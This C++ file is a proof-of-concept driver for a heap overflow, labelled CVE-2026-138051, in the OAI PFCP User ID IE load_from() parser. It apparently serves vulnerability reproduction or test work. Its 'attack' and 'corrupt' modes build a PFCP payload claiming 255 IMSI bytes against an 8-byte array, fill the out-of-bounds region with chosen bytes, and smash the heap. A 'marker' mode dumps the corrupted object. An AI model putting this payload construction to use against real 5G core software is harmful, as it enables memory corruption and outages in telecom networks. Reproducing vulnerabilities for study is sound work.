/* Driver for CVE-2026-138051: OAI PFCP User ID IE (type 141) load_from().
 * The only vendor code is the byte-exact pinned class in slices/user-id-active.inc
 * and the imsi_s/msisdn_s slices. Everything else is harness scaffolding.
 * No network is used: the PFCP IE payload is built locally in memory. */
#include "prelude.h"

#include "slices/imsi-vuln.inc"
#include "slices/msisdn-vuln.inc"

#include "scaffold.h"

namespace pfcp {
#include "slices/user-id-active.inc"
}

#include <cstdio>
#include <cstdlib>
#include <string>

static std::string make_payload(unsigned len) {
  std::string p;
  p.push_back(static_cast<char>(0x01)); /* u1.bf.imsif = 1 */
  p.push_back(static_cast<char>(len & 0xff));
  for (unsigned i = 0; i < len; ++i) {
    if (i < 8)
      p.push_back(static_cast<char>(0x10 + i)); /* in-bounds BCD marker */
    else
      p.push_back(static_cast<char>((i & 1) ? 0x51 : 0x41)); /* chosen OOB */
  }
  return p;
}

static void dump_object(const pfcp::pfcp_user_id_ie* ie, size_t n) {
  const unsigned char* b = reinterpret_cast<const unsigned char*>(ie);
  printf("OBJECT_BYTES %zu:", n);
  for (size_t i = 0; i < n; ++i) printf(" %02x", b[i]);
  printf("\n");
}

static int run_case(const char* which) {
  std::string mode(which);
  std::vector<unsigned> lengths;
  if (mode == "safe") {
    lengths.push_back(8);
  } else if (mode == "attack") {
    lengths.push_back(255);
  } else if (mode == "sweep") {
    unsigned vals[] = {1, 2, 4, 8}; /* all in-bounds for the 8-byte array */
    for (unsigned v : vals) lengths.push_back(v);
  } else if (mode == "corrupt") {
    /* A legal IE, the overflow, then one more allocation: the plain
     * allocator sees the smashed heap and aborts. */
    unsigned vals[] = {8, 255, 16};
    for (unsigned v : vals) lengths.push_back(v);
  } else if (mode == "marker") {
    lengths.push_back(255);
  } else {
    printf("UNKNOWN_MODE %s\n", which);
    return 2;
  }

  for (unsigned len : lengths) {
    std::string payload = make_payload(len);
    std::istringstream is(payload);
    /* Deliberately leak: a corrupted std::string destructor is not the
     * primitive under test, and MARKER must survive to read the object. */
    pfcp::pfcp_user_id_ie* ie = new pfcp::pfcp_user_id_ie();
    printf("BEFORE len=%u payload_bytes=%zu obj_offset_imsi=%ld\n", len,
           payload.size(),
           (long)((char*)&ie->imsi.u1.b[0] - (char*)ie));
    ie->load_from(is);
    printf("LOAD_DONE len=%u num_digits=%u tlv_length=%u\n", len,
           ie->imsi.num_digits, ie->tlv.get_length());
    if (mode == "marker") dump_object(ie, 320);
  }
  printf("CASE_DONE %s\n", which);
  return 0;
}

int main(int argc, char** argv) {
  if (argc < 2) {
    printf("usage: driver safe|attack|sweep|marker\n");
    return 2;
  }
  return run_case(argv[1]);
}
